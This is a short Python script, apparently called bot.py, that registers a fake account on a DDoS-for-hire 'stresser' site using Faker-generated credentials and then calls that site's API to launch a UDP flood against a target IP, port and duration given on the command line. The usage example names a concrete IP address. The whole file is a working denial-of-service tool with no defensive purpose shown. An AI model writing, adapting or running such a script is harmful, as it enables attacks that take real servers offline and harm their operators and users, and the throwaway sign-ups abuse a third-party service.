import sys
import requests
import time
from faker import Faker

fake = Faker()

def send_attack(target_ip, target_port, duration):
    session = requests.Session()
    base_url = "https://etherstress.su"

    # Headers to mimic a browser
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': base_url,
        'Referer': f"{base_url}/signup"
    })

    # 1. Create a temporary account
    random_user = fake.user_name() + str(fake.random_int(min=1000, max=9999))
    random_pass = fake.password(length=12)

    signup_data = {
        'username': random_user,
        'password': random_pass,
        'cpassword': random_pass,
        'tos': 'on'
    }

    print(f"[+] Creating account: {random_user}")
    reg_resp = session.post(f"{base_url}/signup", data=signup_data)
    if reg_resp.status_code != 200:
        print(f"[!] Signup failed: {reg_resp.status_code}")
        return False

    # 2. Send attack via API
    api_url = f"{base_url}/api/start"
    payload = {
        'host': target_ip,
        'port': target_port,
        'duration': duration,
        'method': 'UDPGAME',
        'concurrents': '1.00',
        'threads': '1.00',
        'pps': '1400'
    }

    print(f"[+] Launching attack on {target_ip}:{target_port} for {duration}s")
    time.sleep(1.5)  # Small delay after signup

    resp = session.post(api_url, data=payload)
    print(f"[✓] Attack sent. Response: {resp.status_code} - {resp.text[:200]}")
    return resp.status_code == 200

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python bot.py <TARGET_IP> <TARGET_PORT> <DURATION>")
        print("Example: python bot.py 20.235.92.205 12544 120")
        sys.exit(1)

    ip = sys.argv[1]
    port = sys.argv[2]
    duration = sys.argv[3]

    send_attack(ip, port, duration)